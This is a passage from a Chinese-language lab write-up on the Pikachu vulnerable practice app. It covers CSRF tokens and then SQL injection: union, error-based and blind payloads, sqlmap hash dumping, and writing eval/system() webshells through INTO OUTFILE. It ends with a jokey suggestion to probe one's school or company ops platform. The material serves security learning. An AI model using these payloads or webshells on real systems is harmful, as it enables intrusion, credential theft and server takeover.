对于POST的情形，利用方法和之前的XSS基本一致，也是利用伪造的页面诱导被攻击者自己提交POST请求来完成攻击，这里不再赘述

### CSRF token

依然是修改下信息抓个包看看

![img](./images/84.webp)

发现请求内多了token键值对

```
http://light.asuka39.top:9000/vul/csrf/csrftoken/token_get_edit.php?sex=homo&phonenum=1919810&add=Tokyo&email=114514%40homo.jp&token=472526315b1db6cbdc282246404&submit=submit
```

按照之前的方法尝试一下

```
http://light.asuka39.top:9000/vul/csrf/csrftoken/token_get_edit.php?sex=homo&phonenum=114514&add=Tokyo&email=114514%40homo.jp&token=472526315b1db6cbdc282246404&submit=submit
```

可以看到信息并未被修改，可见token有效防范了CSRF

![img](./images/83.webp)

CSRF有以下几种常见的防范措施：

- 使用token验证
  - 对关键操作增加token参数，token值必须随机
- 使用关于安全的会话管理
  - 不在客户端保存敏感信息（如身份验证信息）
  - 测试直接关闭、退出时的会话过期机制
  - 设置会话过期机制（如长时间无操作自动登录超时）
- 访问控制安全管理
  - 修改敏感信息需要二次验证
  - 敏感信息修改使用POST请求
  - 通过HTTP header中的[Referer](https://baike.baidu.com/item/HTTP_REFERER/5358396?fr=aladdin)来限制原页面
- 增加验证码验证

## SQL Inject

### 概述

在owasp发布的top10排行榜里，注入漏洞一直是危害排名第一的漏洞，其中注入漏洞里面名列榜首的就是数据库注入漏洞。SQL注入是如此的著名，相信就算是没怎么了解过安全领域的路人也有过耳闻

一个严重的SQL注入漏洞，可能会直接导致一家公司破产！

SQL注入漏洞主要形成的原因是在数据交互中，前端的数据传入到后台处理时，没有做严格的判断，导致其传入的“数据”拼接到SQL语句中后，被当作SQL语句的一部分执行。 从而导致数据库受损（拖库、删库、甚至整个服务器权限沦陷）

在构建代码时，一般会从如下几个方面的策略来防止SQL注入漏洞：

- 对传进SQL语句里面的变量进行过滤，不允许危险字符传入
- 使用参数化（Parameterized Query 或 Parameterized Statement）

另外，目前有很多ORM框架会自动使用参数化解决注入问题，但其也提供了“拼接”的方式，所以使用时需要慎重！

SQL注入的主要流程：

1. 注入点探测
   - 自动方式：使用web漏洞扫描工具自动进行注入点发现
   - 手动方式：手工构造SQL Inject测试语句进行注入点发现
2. 信息获取
   - 通过注入点获取期望得到的数据
     - 环境信息：数据库类型、数据库版本、操作系统版本、用户信息等
     - 数据库信息：数据库名称、数据库表、表字段、字段内容（加密内容破解）
3. 获取权限
   - 获取操作系统权限：通过数据库执行shell、上传木马

SQL常见注入点类型：

- 数字型：`user_id=$id`
- 字符型：`user_id='$id'`
- 搜索型：`text LIKE '%{$_GET['search']}%'"`

### 数字型注入（POST）

来看到一个选择查询表单

![img](./images/85.gif)

URL没有变化，故为POST请求。抓个包看看

![img](./images/86.webp)

![img](./images/87.webp)

假设这是一个注入点，我们来猜测一下从前端到后端的传参查询逻辑

```php
PHP：$id=$_POST['id']
SQL：select 字段1,字段2 from 表名 where id = $id
```

构造payload

```sql
1 or 1=1
```

![img](./images/88.webp)

**注入成功**

PHP源码：

```php
<?php

$SELF_PAGE = substr($_SERVER['PHP_SELF'],strrpos($_SERVER['PHP_SELF'],'/')+1);

if ($SELF_PAGE = "sqli_id.php"){
    $ACTIVE = array('','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','active open','','active','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','',);
}

$PIKA_ROOT_DIR =  "../../";
include_once $PIKA_ROOT_DIR . 'header.php';

include_once $PIKA_ROOT_DIR."inc/config.inc.php";
include_once $PIKA_ROOT_DIR."inc/function.php";
include_once $PIKA_ROOT_DIR."inc/mysql.inc.php";

$link=connect();
$html='';

if(isset($_POST['submit']) && $_POST['id']!=null){
    //这里没有做任何处理，直接拼到select里面去了,形成SQL注入
    $id=$_POST['id'];
    $query="select username,email from member where id=$id";
    $result=execute($link, $query);
    //这里如果用==1,会严格一点
    if(mysqli_num_rows($result)>=1){
        while($data=mysqli_fetch_assoc($result)){
            $username=$data['username'];
            $email=$data['email'];
            $html.="<p class='notice'>hello,{$username} <br />your email is: {$email}</p>";
        }
    }else{
        $html.="<p class='notice'>您输入的user id不存在，请重新输入！</p>";
    }
}

?>
```

登录到MySQL看看pikachu的数据库

```sql
mysql> show tables;
+-------------------+
| Tables_in_pikachu |
+-------------------+
| httpinfo          |
| member            |
| message           |
| users             |
| xssblind          |
+-------------------+
5 rows in set (0.00 sec)
```

看看表member的字段

```sql
mysql> desc member;
+----------+------------------+------+-----+---------+----------------+
| Field    | Type             | Null | Key | Default | Extra          |
+----------+------------------+------+-----+---------+----------------+
| id       | int(10) unsigned | NO   | PRI | NULL    | auto_increment |
| username | varchar(66)      | NO   |     | NULL    |                |
| pw       | varchar(128)     | NO   |     | NULL    |                |
| sex      | char(10)         | NO   |     | NULL    |                |
| phonenum | varchar(255)     | NO   |     | NULL    |                |
| address  | varchar(255)     | NO   |     | NULL    |                |
| email    | varchar(255)     | NO   |     | NULL    |                |
+----------+------------------+------+-----+---------+----------------+
7 rows in set (0.00 sec)
```

先做一个正常的查询操作

```sql
mysql> select username,email from member where id=1;
+----------+-------------------+
| username | email             |
+----------+-------------------+
| vince    | vince@pikachu.com |
+----------+-------------------+
1 row in set (0.00 sec)
```

然后来复现一下注入操作

```sql
mysql> select username,email from member where id=1 or 1=1;
+----------+-------------------+
| username | email             |
+----------+-------------------+
| vince    | vince@pikachu.com |
| allen    | allen@pikachu.com |
| kobe     | kobe@pikachu.com  |
| grady    | grady@pikachu.com |
| kevin    | kevin@pikachu.com |
| lucy     | lucy@pikachu.com  |
| lili     | 114514@homo.jp    |
+----------+-------------------+
7 rows in set (0.00 sec)
```

似乎混进了一些奇怪的东西，是谁干的

可以看到所有数据都被遍历出来了

### 字符型注入（GET）

是一个输入字符串查询数据的表单

![img](./images/89.gif)

**人类恶显现**

猜测一下查询逻辑

```php
PHP：$username=$_GET['username']
SQL：select 字段1,字段2 from 表名 where username = 'lili';
```

构造payload
单引号负责闭合SQL语句中字符串的前单引号，#号负责注释掉后单引号

```sql
lili' or 1=1 #
```

![img](./images/90.webp)

**注入成功**

后端源码片段

```php
<?php

$SELF_PAGE = substr($_SERVER['PHP_SELF'],strrpos($_SERVER['PHP_SELF'],'/')+1);

if ($SELF_PAGE = "sqli_str.php"){
    $ACTIVE = array('','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','active open','','','active','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','');
}

$PIKA_ROOT_DIR =  "../../";
include_once $PIKA_ROOT_DIR . 'header.php';

include_once $PIKA_ROOT_DIR."inc/config.inc.php";
include_once $PIKA_ROOT_DIR."inc/function.php";
include_once $PIKA_ROOT_DIR."inc/mysql.inc.php";

$link=connect();
$html='';

if(isset($_GET['submit']) && $_GET['name']!=null){
    //这里没有做任何处理，直接拼到select里面去了
    $name=$_GET['name'];
    //这里的变量是字符型，需要考虑闭合
    $query="select id,email from member where username='$name'";
    $result=execute($link, $query);
    if(mysqli_num_rows($result)>=1){
        while($data=mysqli_fetch_assoc($result)){
            $id=$data['id'];
            $email=$data['email'];
            $html.="<p class='notice'>your uid:{$id} <br />your email is: {$email}</p>";
        }
    }else{

        $html.="<p class='notice'>您输入的username不存在，请重新输入！</p>";
    }
}

?>
```

数据库内容不再赘述

### 搜索型注入

是一个支持模糊查询的表单

![img](./images/91.gif)

模糊查询在SQL语句中是这样实现的

```sql
select * from member where username like '%l%';
```

原理知道了，构造payload

```sql
xxx%' or 1=1 #
```

![img](./images/92.webp)

**注入成功**

### XX型注入

作为介绍，先来看后端源码

```php
<?php

$SELF_PAGE = substr($_SERVER['PHP_SELF'],strrpos($_SERVER['PHP_SELF'],'/')+1);

if ($SELF_PAGE = "sqli_search.php"){
    $ACTIVE = array('','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','active open','','','','','active','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','');
}

$PIKA_ROOT_DIR =  "../../";
include_once $PIKA_ROOT_DIR . 'header.php';

include_once $PIKA_ROOT_DIR."inc/config.inc.php";
include_once $PIKA_ROOT_DIR."inc/function.php";
include_once $PIKA_ROOT_DIR."inc/mysql.inc.php";

$link=connect();
$html='';

if(isset($_GET['submit']) && $_GET['name']!=null){
    //这里没有做任何处理，直接拼到select里面去了
    $name=$_GET['name'];
    //这里的变量是字符型，需要考虑闭合
    $query="select id,email from member where username=('$name')";

    //这里用括号来拼接变量字符
    $result=execute($link, $query);
    if(mysqli_num_rows($result)>=1){
        while($data=mysqli_fetch_assoc($result)){
            $id=$data['id'];
            $email=$data['email'];
            $html.="<p class='notice'>your uid:{$id} <br />your email is: {$email}</p>";
        }
    }else{

        $html.="<p class='notice'>您输入的username不存在，请重新输入！</p>";
    }
}

?>
```

实际上，开发人员常用千奇百怪层出不穷的拼接方法拼接SQL语句

构造payload

```sql
xxx') or 1=1 #
```

![img](./images/90.webp)

**注入成功**

讲到这里你可能会感到疑惑：在看不到源码的情况下我们怎样判断注入点、构造闭合呢？

实际上，判断注入点和构造注入方式需要大量有技巧的尝试和丰富的经验

我们可以用不同的方式试探注入点，比如：尝试特殊字符、看报错信息、尝试构造不同的闭合、构造永真和永假逻辑式试探是否成功注入……

另外，补充一些SQL语句的注释规则：

- 从`#`到行尾
- 从`--`序列到行尾

  - 要求序列后面至少跟一个空格符（空格、tab、换行符等）
  - 该语法与标准SQL注释语法略有不同
- 从`/*`序列到`*/`序列

  - 允许跨越多行

### 数据获取

union联合查询可以让数据库进行多次查询

注意联合查询的字段数必须和主查询数一致，如下例：

```sql
select 字段1-1,字段1-2 from 表名1 where 变量1 union select 字段2-1,字段2-2 from 表名2
```

还有一些SQL内置函数，可以用来获取数据库信息。如：

```sql
查询数据库名称：select database();
查询数据库用户：select user();
查询数据库版本：select version();
```

在看不见源码的情况下，要想进行联合查询就必须猜测主查询的字段数

我们常用`order by`语句和二分法进行字段数猜测

`order by n`可以让数据库对查询到字段n的数据进行排序，当n大于查询字段数时就会报错

```sql
select 字段1-1,字段1-2 from 表名1 where 变量1 order by 数字;
```

然后就可以利用order by进行二分法猜测查询字段数了

![img](./images/93.gif)

如图，说明字段数为2

知道字段数后就可以来构造payload了

以获取数据库名称和版本为例

```sql
a' union select database(),version() #
```

![img](./images/94.webp)

**数据获取成功**

也可以用无意义的查询填充字段数

```sql
a' union select user(),1 #
```

![img](./images/95.webp)

**成功**

### information_schema

MySQL自带的information_schema表里也存放了大量重要信息

- SCHEMATA表

  - 提供当前MySQL实例中所有数据库的信息
  - 是`show databases`的结果
- TABLES表

  - 提供关于数据库中表的信息
  - 详细表述某个表属于哪个schema、表类型、表引擎、创建时间等信息
  - 是`show tables from schemaname`的结果
- COLUMNS表：

  - 提供表中的列信息
  - 详细表述了某张表的所有列及其信息
  - 是`show columns from schemaname.tablename`的结果

鉴于内容较多这里不详细表述，建议翻阅[MySQL官方文档](https://dev.mysql.com/doc/refman/8.0/en/information-schema.html)

下面来介绍一下一次SQL注入的简单完整流程

特殊字符测试–>数据库报错，确认内容被拼接入语句中–>order by语句测试–>union联合查询–>拿到当前数据库信息–>利用information_schema进一步获取更多信息–>针对所需获取数据库内容

前面的步骤都已叙述过，下面来详细介绍information_schema的利用

在已经查询出数据库名为pikachu后，构造payload

```sql
a' union select table_schema,table_name from information_schema.tables where table_schema='pikachu' #
```

![img](./images/96.webp)

可以看到数据库pikachu的所有表的名称已经被遍历出来了

表users可能有我们想要的用户信息，构造payload

```sql
a' union select table_name,column_name from information_schema.columns where table_name='users' #
```

![img](./images/97.webp)

现在表users的所有列信息都已被遍历出来了

username和password是我们所需的数据，构造payload

```sql
a' union select username,password from users #
```

![img](./images/98.webp)

现在所有用户名和对应经过彩虹表加密的密码都被遍历出来了

加密的信息可以利用网上的[反向查询](https://www.cmd5.com/)查出明文

![img](./images/99.png)

通过相似的操作我们还可以获取数据库中的其他信息

如此，整个数据库都已被拿下

### SQL函数报错的利用

在MySQL中我们可以通过使用一些指定的函数来制造报错并在其中嵌入表达式，进而利用报错获取设定的信息

当然，前提是后台没有对数据库报错信息进行屏蔽或处理

常用的制造报错的函数

- `updatexml()`：MySQL对XML文档数据进行查询和修改的XPath函数
- `extractvalue()`：MySQL对XML文档数据进行查询的XPath函数
- `floor()`：MySQL小数取整函数

#### updatexml()

先来介绍`updatexml()`函数

语法：`UPDATE(XML_document,XPath_string,new_value);`

- `XML_document`是string格式，为XML文档对象的名称
- `XPath_string`是XPath格式的字符串，定位必须有效
- `new_value`是string格式，替换查找到的符合条件的数据
- 总而言之就是对`XML_document`文档里`XPath_string`里的内容用`new_value`进行替换

依旧是GET表单

![img](./images/89.gif)

输入单引号返回数据库报错，说明有可能是注入点

利用`updatexml()`构造payload获取报错信息

1和0是随便设定的错误数值，目的是让数据库返回报错信息

```sql
x' and updatexml(1,version(),0) #
```

页面返回报错信息

```sql
XPATH syntax error: '.26-0ubuntu0.18.04.1-log'
```

返回的信息没有全部打印出来，我们可以利用`concat()`函数进行字符串拼接

```sql
x' and updatexml(1,concat(0x7e,version()),0) #
```

`0x7e`是随便设定的字符`~`，无需深究

```sql
XPATH syntax error: '~5.7.26-0ubuntu0.18.04.1-log'
```

返回完整报错，注入成功

构造payload进一步获取更多信息

获取数据库名

```sql
x' and updatexml(1,concat(0x7e,database()),0) #
XPATH syntax error: '~pikachu'
```

利用information_schema

```sql
x' and updatexml(1,concat(0x7e,(select table_name from information_schema.tables where table_schema='pikachu')),0) #
Subquery returns more than 1 row
```

报错一次只能显示一行，我们利用`limit`子句限制行数一次一个进行表名获取

- 语法：select * from tableName limit i,n
  - tableName：表名
  - i：查询结果的索引值（默认从0开始）
  - n：查询结果返回的数量

```sql
x' and updatexml(1,concat(0x7e,(select table_name from information_schema.tables where table_schema='pikachu' limit 0,1)),0) #
XPATH syntax error: '~httpinfo'
```

获取到一个表名，接下来改一改索引值继续查询，不再赘述

查询到数据表users，同样的思路构造payload查询字段

```sql
x' and updatexml(1,concat(0x7e,(select table_name from information_schema.columns where table_name='users' limit 0,1)),0) #
XPATH syntax error: '~users'
```

获取到列名称后再来获取数据

```sql
x' and updatexml(1,concat(0x7e,(select username from users limit 0,1)),0) #
XPATH syntax error: '~admin'
x' and updatexml(1,concat(0x7e,(select password from users where username='admin' limit 0,1)),0) #
XPATH syntax error: '~e10adc3949ba59abbe56e057f20f883'
```

重复同样的操作我们就可以拿下整个数据库了

#### extractvalue()

`extractvalue()`函数的作用是从目标XML中返回包含所查询值的字符串

语法：`ExtractValue(XML_document,XPath_string);`

- `XML_document`是string格式，为XML文档对象的名称
- `XPath_string`是XPath格式的字符串，同样定位必须有效

对于同样的表单，构造payload

```sql
x' and extractvalue(0,concat(0x7e,version())) #
XPATH syntax error: '~5.7.26-0ubuntu0.18.04.1-log'
```

**注入成功**

#### floor()

`floor()`报错注入准确地说应该是`floor`、`count`、`group by`冲突报错，`count(*)`、`rand()`、`group by`三者缺一不可

payload如下

```sql
a' and (select 2 from (select count(*),concat(version(),floor(rand(0)*2))x from information_schema.tables group by x)a) #
```

- `count()`函数：计数函数，用来计算数据总和的函数，该函数结果集只有一个。
- `floor()`函数+`rand()`函数：获取0或1的整数值
- `group by`函数：在对数据进行分组时会先看虚拟表中是否存在这个值，不存在就插入；存在的话`count()`加1，在使用`group by`时`floor(rand(0)*2)`会被执行一次，若虛表不存在记录，插入虚表时会再执行一次

这个payload较为复杂，待我深入学习SQL后再详细解析

```sql
Duplicate entry '5.7.26-0ubuntu0.18.04.1-log1' for key ''
```

**注入成功**

### “insert/update”注入

#### insert

一个常见的注册表单

![img](./images/100.webp)

注册操作一般是用insert语句进行数据插入，如下：

```sql
insert into member(username,pw,sex,phonenum,email,address) values('x',114514,19,19,8,10)
```

构造闭合

```sql
insert into member(username,pw,sex,phonenum,email,address) values('x' or updatexml(1,concat(0x7e,database()),0) or ',114514,19,19,8,10)
```

故payload如下

```sql
' or updatexml(1,concat(0x7e,database()),0) or '
XPATH syntax error: '~pikachu'
```

**返回报错，注入成功**

剩下的步骤大同小异，不再赘述

#### update

随便注册一个账号，登录进去，修改个人信息

![img](./images/101.webp)

这里修改数据库信息就可能存在update注入漏洞，注入原理和insert漏洞几乎一样

使用之前的payload

```sql
' or updatexml(1,concat(0x7e,database()),0) or '
```

除了填payload之外其他表单也要随便填满才能被提交后台

```sql
XPATH syntax error: '~pikachu'
```

**注入成功**

### “delete”注入

一个留言板，和之前的存储型XSS是一样的甚至还留着上次XSS注入的痕迹

![img](./images/102.webp)

可以看到有个删除按钮，点下删除，BurpSuite抓个包看看

![img](./images/103.webp)

可以看到前端向后台提交了一个包含了留言对应ID的GET请求，数据库就会根据传入的ID进行删除操作

针对ID构造payload

```sql
1 or updatexml(1,concat(0x7e,database()),0)
```

但因为是GET请求，payload还要进行URL编码才能生效

使用BurpSuite自带的URL编码功能

```sql
1+or+updatexml(1,concat(0x7e,database()),0)
```

![img](./images/104.webp)

**注入成功**

来看看后端源码片段

```php
<?php

$SELF_PAGE = substr($_SERVER['PHP_SELF'],strrpos($_SERVER['PHP_SELF'],'/')+1);

if ($SELF_PAGE = "sqli_del.php"){
    $ACTIVE = array('','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','active open','','','','','','','active','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','');
}

$PIKA_ROOT_DIR =  "../../";
include_once $PIKA_ROOT_DIR . 'header.php';

include_once $PIKA_ROOT_DIR . "inc/config.inc.php";
include_once $PIKA_ROOT_DIR . "inc/function.php";
include_once $PIKA_ROOT_DIR . "inc/mysql.inc.php";

$link=connect();
$html='';
if(array_key_exists("message",$_POST) && $_POST['message']!=null){
    //插入转义
    $message=escape($link, $_POST['message']);
    $query="insert into message(content,time) values('$message',now())";
    $result=execute($link, $query);
    if(mysqli_affected_rows($link)!=1){
        $html.="<p>出现异常，提交失败！</p>";
    }
}

// if(array_key_exists('id', $_GET) && is_numeric($_GET['id'])){
//没对传进来的id进行处理，导致DEL注入
if(array_key_exists('id', $_GET)){
    $query="delete from message where id={$_GET['id']}";
    $result=execute($link, $query);
    if(mysqli_affected_rows($link)==1){
        header("location:sqli_del.php");
    }else{
        $html.="<p style='color: red'>删除失败,检查下数据库是不是挂了</p>";
    }
}

?>
```

### “http header”注入

有些时候后台开发人员为了验证客户端头部信息（如cookie验证）或者通过http header获取客户端的一些信息（如useragent、accept字段等）会对客户端http header信息进行获取并使用SQL进行处理。此时如果没有足够的安全考虑则可能会导致基于http header的SQL注入漏洞

一个登录表单，用提示给的账号密码登录进去看看

![img](./images/105.webp)

可以看到后端很可能获取了我们的http header信息

抓个包看看

![img](./images/106.webp)

![img](./images/107.webp)

第一个POST请求是登录请求，所以第二个GET请求就有可能是用来获取http header信息用的

将User-Agent（其他也行，根据情况而定）修改成单引号引发报错试试

![img](./images/108.webp)

现在基本可以确定这里存在http header注入漏洞了

合理猜测数据库使用了`insert()`函数进行处理，构造payload

```sql
' or updatexml(1,concat(0x7e,database()),0) or '
```

扔到User-Agent里

![img](./images/109.webp)

**注入成功**

还有一种注入的可能性，就是针对cookie字段里的登录信息进行注入

![img](./images/110.webp)

对ant[uname]构造payload

```sql
' or updatexml(1,concat(0x7e,database()),0) or '
```

![img](./images/111.webp)

**注入成功**

### 布尔盲注

在有些情况下，后台使用了错误消息屏蔽方法屏蔽了报错信息，此时我们无法在根据报错信息来进行注入判断，这种情况下的注入称为“盲注”

布尔盲注针对的主要症状

- 没有报错信息
- 不管输入正确与否都只显示两种情况
- 在输入正确的情况下输入`and 1=1/and 1=2`可以判断

来看看场景

![img](./images/112.gif)

发现无论输入什么前端都只返回正确或错误，尝试输入之前的payload也不奏效

输入个存在的用户发现返回正常，在后面补个条件试试

```sql
lili' and 1=1 #
lili' and 1=2 #
```

![img](./images/113.gif)

发现此时查询结果根据后面的逻辑式真假而变化，可以判定这是一个布尔盲注点

来尝试构造payload

```sql
lili' and length(database())>8 #
lili' and ascii(substr(database(),1,1))>113 #
```

语法：`substr(string,pos,len)`

- `string`：指定要截取的字符串
- `pos`：从字符串的何处开始
- `len`：要截取的字符串长度

这个payload原理是先用二分法筛选并根据后台返回的输入正确与否判断数据库名字长度，然后截取数据库名字符串并转成ASCII码并再次利用同样的手段来一个个判断字母从而锁定整个数据库名

- *这样的方法非常麻烦，通常我们会使用脚本和工具（如SQLmap）来进行盲注*

这样一来我们就可以一步步筛取关键信息了，比如

```sql
lili' and ascii(substr((select table_name from information_schema.tables where table_schema='database()' limit 0,1),1,1))>113 #
```

### 时间盲注

如果说布尔盲注还能看到真或假的回显的话，那么时间盲注就是什么都看不到了

但办法总比困难多，世界上依旧有藏不住的东西——时间，我们可以通过判断后台执行的时间来确认注入

这次是一个真正油盐不进的输入框

![img](./images/114.webp)

但是我们来尝试一下这个payload

```sql
lili' and sleep(5)#
```

![img](./images/115.webp)

页面等待了整整5秒后端才有回应，说明`sleep()`被函数成功执行了，可以进行时间盲注

利用`sleep()`函数代替真假判断注入，构造payload

```sql
lili' and if((substr(database(),1,1))='p',sleep(5),null)#
```

语法：`if(a,b,c)`

- 若a为真则返回b
- 若a为假则返回c

payload意为抽取数据库名做判断，若为真则延迟，若为假则不延迟

![img](./images/115.webp)

剩下的和布尔盲注一致，不再赘述

### 通过SQL注入进行服务器远程控制

一句话木马是一种短小精悍的木马客户端，隐蔽性好且功能强大，如

- PHP：`<?php @eval($_POST['chopper']);?>`
- ASP：`<%eval request("chopper")%>`
- ASP.NET：`<%@ Page Language="Jscript"%><%eval(Request.Item["chopper"],"unsafe");%>`

通过SQL注入漏洞我们可以给服务器写入恶意代码，如

- ```sql
  select 1,2 into outfile "/var/www/html/1.txt"
  ```

  - `into outfile`将`select`的结果写入到指定目录的1.txt中
  - 在一些没有回显的注入中可以使用into outfile将结果写入到指定文件中然后访问获取结果

当然这样做是有前提条件的

- 需要知道远程目录
- 需要远程目录有写入权限
- 需要数据库开启`secure_file_priv`

```sql
lili' union select "<?php @eval($_GET['test'])?>",2 into outfile "/var/www/html/1.php" #
```

通过GET请求访问刚才写入的php文件并远程代码执行

```php
/1.php?test=phpinfo();
```

因为更改MySQL权限略麻烦，这里贴张网上的图代替

![img](./images/116.webp)

通过相似的操作也可以对服务器操作系统进行远程命令执行

```sql
lili' union select "<?php system($_GET['cmd'])?>",2 into outfile "/var/www/html/2.php" #
```

访问文件传入命令

```php
/2.php?cmd=ifconfig
```

![img](./images/117.webp)

服务器的网络配置就被打印出来了

此时我们还可以进一步利用工具（如中国菜刀、中国蚁剑等）来进行方便快捷的远程代码和命令执行

### SQL inject漏洞爆破

构造payload，让页面返回是否存在这个表

```sql
lili' and exists(select * from a) #
```

返回报错

```sql
Table 'pikachu.a' doesn't exist
```

我们抓一下刚刚返回报错的这个包，设置变量，爆破表名

![img](./images/118.webp)

由于没找到合适的字典，这里只随便演示一下

![img](./images/119.webp)

**爆破成功**

### 宽字节注入

有些后端开发人员会使用`addslashes()`、`mysql_real_escape_string()`、`mysql_escape_string()`这类函数来对特殊字符进行转义

比如pikachu使用的就是`addslashes()`，这个函数会对`'`、`"`、`\`、`NULL`用`\`进行转义

但是当数据库使用GBK编码时我们可以构造宽字节绕过转义

比如`\`的编码是`%5c`，我们使用`%df`将转义构造成`%df%5c`（繁体字“連”）来绕过对`'`的转义

```sql
lili%df' or 1=1 #
```

![img](./images/120.webp)

出了些小差错，发现只能在BurpSuite里成功回显，原因不明

### SQLmap的使用入门

SQLmap是一个经典强大的基于python的开源SQL注入脚本

- *[GitHub](https://github.com/sqlmapproject/sqlmap)*
- *[官网](https://sqlmap.org/)*

以之前步骤麻烦的布尔盲注为例

先获取GET请求的URL

```
http://light.asuka39.top:9000/vul/sqli/sqli_blind_b.php?name=111&submit=%E6%9F%A5%E8%AF%A2
```

使用SQLmap来测试是否存在SQL注入漏洞

```sql
python sqlmap.py -u "http://light.asuka39.top:9000/vul/sqli/sqli_blind_b.php?name=111&submit=%E6%9F%A5%E8%AF%A2"
sqlmap identified the following injection point(s) with a total of 71 HTTP(s) requests:
---
Parameter: name (GET)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: name=111' AND (SELECT 7425 FROM (SELECT(SLEEP(5)))xRcn) AND 'ZFlw'='ZFlw&submit=%E6%9F%A5%E8%AF%A2

    Type: UNION query
    Title: Generic UNION query (NULL) - 2 columns
    Payload: name=111' UNION ALL SELECT NULL,CONCAT(0x717a627871,0x4b674d50556f73617967554c514d45494f4a41736662694376737a73644f5671726b6b5049794567,0x7170707171)-- -&submit=%E6%9F%A5%E8%AF%A2
---
```

可以看到SQLmap测试到一个SQL注入漏洞，参数是name，请求方式是GET，使用了union查询并给出payload

然后来获取数据库名

```shell
python sqlmap.py -u "http://light.asuka39.top:9000/vul/sqli/sqli_blind_b.php?name=111&submit=%E6%9F%A5%E8%AF%A2" --current-db
```

这样就获取到了数据库名pikachu，附带获取到MySQL版本、Web服务器应用版本和操作系统信息

```sql
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: name (GET)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: name=111' AND (SELECT 7425 FROM (SELECT(SLEEP(5)))xRcn) AND 'ZFlw'='ZFlw&submit=%E6%9F%A5%E8%AF%A2

    Type: UNION query
    Title: Generic UNION query (NULL) - 2 columns
    Payload: name=111' UNION ALL SELECT NULL,CONCAT(0x717a627871,0x4b674d50556f73617967554c514d45494f4a41736662694376737a73644f5671726b6b5049794567,0x7170707171)-- -&submit=%E6%9F%A5%E8%AF%A2
---
[00:45:27] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu 18.04 (bionic)
web application technology: Apache 2.4.29, PHP
back-end DBMS: MySQL >= 5.0.12
[00:45:27] [INFO] fetching current database
current database: 'pikachu'
```

现在来获取数据库内的表

```sql
python sqlmap.py -u "http://light.asuka39.top:9000/vul/sqli/sqli_blind_b.php?name=111&submit=%E6%9F%A5%E8%AF%A2" -D pikachu --tables
[00:49:13] [INFO] fetching tables for database: 'pikachu'
Database: pikachu
[5 tables]
+----------+
| member   |
| httpinfo |
| message  |
| users    |
| xssblind |
+----------+
```

获取users表里的列名

```sql
python sqlmap.py -u "http://light.asuka39.top:9000/vul/sqli/sqli_blind_b.php?name=111&submit=%E6%9F%A5%E8%AF%A2" -D pikachu -T users --columns
[00:50:47] [INFO] fetching columns for table 'users' in database 'pikachu'
Database: pikachu
Table: users
[4 columns]
+----------+------------------+
| Column   | Type             |
+----------+------------------+
| level    | int(11)          |
| id       | int(10) unsigned |
| password | varchar(66)      |
| username | varchar(30)      |
+----------+------------------+
```

获取username和password，SQLmap发现存在哈希值，使用SQLmap自带的字典进行哈希碰撞

```sql
python sqlmap.py -u "http://light.asuka39.top:9000/vul/sqli/sqli_blind_b.php?name=111&submit=%E6%9F%A5%E8%AF%A2" -D pikachu -T users -C username,password --dump
[00:52:56] [INFO] starting 16 processes
[' for user '00:52:58pikachu] [' cracked password '] current status: 00224... \000000
['NFO00:52:58] cracked password '] [123456INFO' for user '] current status: 0102t... |admin
[] cracked password '00:53:02abc123] [' for user 'INFOtest] current status: hausv... -'
Database: pikachu
Table: users
[3 entries]
+----------+-------------------------------------------+
| username | password                                  |
+----------+-------------------------------------------+
| admin    | e10adc3949ba59abbe56e057f20f883e (123456) |
| pikachu  | 670b14728ad9902aecba32e22fa4f6bd (000000) |
| test     | e99a18c428cb38d5f260853678922e03 (abc123) |
+----------+-------------------------------------------+
```

账号和对应的密码都已被获取

整个注入过程不到5分钟，可以说非常方便快捷

SQLmap还有非常多强大的功能，更多的使用方法参见[官方WIKI](https://github.com/sqlmapproject/sqlmap/wiki)和其他网络资料

### SQL注入漏洞的防范

- 代码层面
  - 对输入进行严格的转义和过滤
    - 对前端输入的特殊符号进行转义
    - 设置黑名单过滤输入
  - 使用预处理和参数化（推荐）
    - 先对SQL语句进行PDO预处理，后将输入作为参数传入
- 网络层面
  - 通过WAF（Web Application Firewall）设备启用防SQL注入策略
  - 使用第三方云端防护

## RCE

### 概述

RCE（Remote Command/Code Execute）漏洞，可以让攻击者直接向后台服务器远程注入操作系统命令或者代码，从而控制后台系统。

- 远程系统命令执行
  - 一般出现这种漏洞，是因为应用系统从设计上需要给用户提供指定的远程命令操作的接口，比如我们常见的路由器、防火墙、入侵检测等设备的web管理界面
  - 一般会给用户提供一个ping操作的web界面，用户从web界面输入目标IP，提交后，后台会对该IP地址进行一次ping测试，并返回测试结果。 而如果设计者在完成该功能时，没有做严格的安全控制，则可能会导致攻击者通过该接口提交意想不到的命令，从而让后台进行执行，从而控制整个后台服务器
  - 现在很多的甲方企业都开始实施自动化运维，大量的系统操作会通过"自动化运维平台"进行操作。 在这种平台上往往会出现远程系统命令执行的漏洞，不信的话现在就可以找学校或公司运维部的系统测试一下，也许会有意想不到的“收货”
- 远程代码执行
